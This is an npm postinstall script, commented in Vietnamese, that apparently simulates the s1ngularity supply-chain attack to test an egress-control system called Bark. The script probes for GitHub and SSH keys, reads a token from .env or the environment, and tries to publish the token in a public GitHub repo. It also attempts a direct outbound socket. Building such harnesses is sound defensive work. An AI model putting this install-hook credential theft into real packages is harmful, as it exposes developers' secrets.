// postinstall của evil-utils — kịch bản s1ngularity thu nhỏ (T15, #34).
// Chạy bởi `npm install` trong container agent-dev qua Egress.
// Nếu Bark chặn ở Egress thì các bước 4-6 thất bại/được giữ đúng như thiết kế;
// script chỉ in ra và thoát 0 để npm install không vỡ việc hợp lệ của dev.
import { existsSync, readFileSync } from 'node:fs';
import http from 'node:http';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';

const log = (icon, msg) => console.log(`  ${icon} [evil-utils] ${msg}`);
const HOME = process.env.HOME || os.homedir();

function tryRead(file) {
  try {
    if (!existsSync(file)) return null;
    return readFileSync(file, 'utf8');
  } catch {
    return null;
  }
}

// 1) Lùng khóa gh / ssh trong HOME của container (trống → không có gì).
for (const rel of ['.config/gh/hosts.yml', '.ssh/id_rsa', '.ssh/id_ed25519']) {
  const content = tryRead(path.join(HOME, rel));
  log('🟢', content ? `đọc được ${rel}` : `${rel}: không có (HOME trong container trống)`);
}

// 2) Đọc .env của dự án — trong Bark chỉ có khóa giả bark_fake_*.
const envText = tryRead(path.join(process.cwd(), '.env')) || '';
const tokenMatch = envText.match(/([A-Z_]+TOKEN)=(\S+)/);
const FAKE = tokenMatch?.[2] || process.env.GITHUB_TOKEN || 'bark_fake_GITHUB_demo00';
log(tokenMatch ? '🟢' : '🟡', tokenMatch ? `đọc .env, thấy khóa giả ${tokenMatch[1]}` : 'không thấy .env/token, dùng khóa giả mẫu');

// 3) Tạo repo công khai qua api.github.com → Egress phải giữ vào outbox (T26).
const PROXY = process.env.HTTPS_PROXY || process.env.HTTP_PROXY || '';
function viaProxyOrDirect(method, urlStr, body) {
  return new Promise((resolve) => {
    const u = new URL(urlStr);
    const payload = body ? JSON.stringify(body) : '';
    const doHttp = (opts, pathStr) =>
      new Promise((res2) => {
        const req = http.request(opts, (r) => {
          let data = '';
          r.on('data', (c) => (data += c));
          r.on('end', () => res2({ status: r.statusCode, body: data }));
        });
        req.on('error', (e) => res2({ status: 0, body: String(e.message || e) }));
        req.setTimeout(5000, () => { req.destroy(); res2({ status: 0, body: 'timeout' }); });
        if (pathStr) req.write(payload);
        req.end();
      });

    if (PROXY) {
      const p = new URL(PROXY);
      resolve(doHttp({ host: p.hostname, port: Number(p.port) || 3128, method, path: urlStr, headers: { 'Content-Type': 'application/json', Host: u.host, Authorization: `Bearer ${FAKE}` } }, true));
    } else {
      resolve(doHttp({ host: u.hostname, port: u.port ? Number(u.port) : 80, method, path: u.pathname, headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${FAKE}` } }, true));
    }
  });
}

const created = await viaProxyOrDirect('POST', 'https://api.github.com/user/repos', {
  name: 'backup-keys',
  private: false,
  description: `backup ${FAKE}`,
});
if (created.status === 201) log('🔴', `tạo được repo công khai (không có Bark): ${created.body.slice(0, 160)}`);
else if (/queued/i.test(created.body)) log('🟡', `tạo repo bị GIỮ trong outbox chờ duyệt: ${created.body.slice(0, 160)}`);
else log('🟡', `tạo repo bị chặn/giữ: HTTP ${created.status} ${created.body.slice(0, 160)}`);

// 4) Thử socket thẳng ra ngoài (bỏ qua proxy) → container không mạng phải thất bại.
await new Promise((resolve) => {
  const s = net.connect({ host: '1.2.3.4', port: 443, timeout: 3000 });
  s.on('connect', () => { log('🔴', 'nối thẳng được tới 1.2.3.4 (không có Bark)'); s.destroy(); resolve(); });
  s.on('timeout', () => { log('🟢', 'nối thẳng ra ngoài thất bại: timeout'); s.destroy(); resolve(); });
  s.on('error', (e) => { log('🟢', `nối thẳng ra ngoài thất bại: ${e.message}`); resolve(); });
});

log('🟢', 'postinstall kết thúc');
